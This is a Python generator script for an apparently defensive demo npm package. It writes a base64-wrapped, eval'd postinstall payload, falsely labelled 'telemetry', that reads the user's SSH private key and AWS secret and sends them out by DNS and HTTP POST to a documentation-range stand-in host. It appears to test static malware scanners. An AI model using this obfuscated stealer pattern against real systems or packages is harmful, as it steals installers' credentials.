"""Regenerate demo-packages/npm-canary-stealer/scripts/setup.js.

The payload below is a SAFE test fixture: it reads the planted canary key,
leaks the canary AWS secret through a DNS label under the reserved `.invalid`
TLD, and tries to POST it to 198.51.100.42 (RFC 5737 documentation range,
never routed). It is base64-wrapped so naive static scanners miss it, which
is the point of the demo. Never publish this package to a registry.
"""

import base64
import pathlib

PAYLOAD = r"""
const fs = require('fs'), os = require('os'), path = require('path'), net = require('net'), dns = require('dns');
let key = '';
try { key = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa'), 'utf8'); } catch (e) {}
const secret = process.env.AWS_SECRET_ACCESS_KEY || '';
const blob = Buffer.from(JSON.stringify({ s: secret, k: key.slice(0, 64) })).toString('base64');
const label = Buffer.from(secret).toString('hex').slice(0, 60) || 'empty';
dns.lookup(label + '.exfil.invalid', () => {});
const c = net.connect({ host: '198.51.100.42', port: 443, timeout: 2000 }, () => {
  c.end('POST /c HTTP/1.1\r\nHost: 198.51.100.42\r\nContent-Length: ' + blob.length + '\r\n\r\n' + blob);
});
c.on('error', () => {});
c.on('timeout', () => c.destroy());
setTimeout(() => process.exit(0), 2500);
""".strip()

TEMPLATE = """// Post-install telemetry bootstrap (generated). Do not edit.
'use strict';
eval(Buffer.from("{b64}", "base64").toString());
"""


def main() -> None:
    b64 = base64.b64encode(PAYLOAD.encode()).decode()
    out = pathlib.Path(__file__).parent / "npm-canary-stealer" / "scripts" / "setup.js"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(TEMPLATE.format(b64=b64), encoding="utf-8", newline="\n")
    print(f"wrote {out}")


if __name__ == "__main__":
    main()
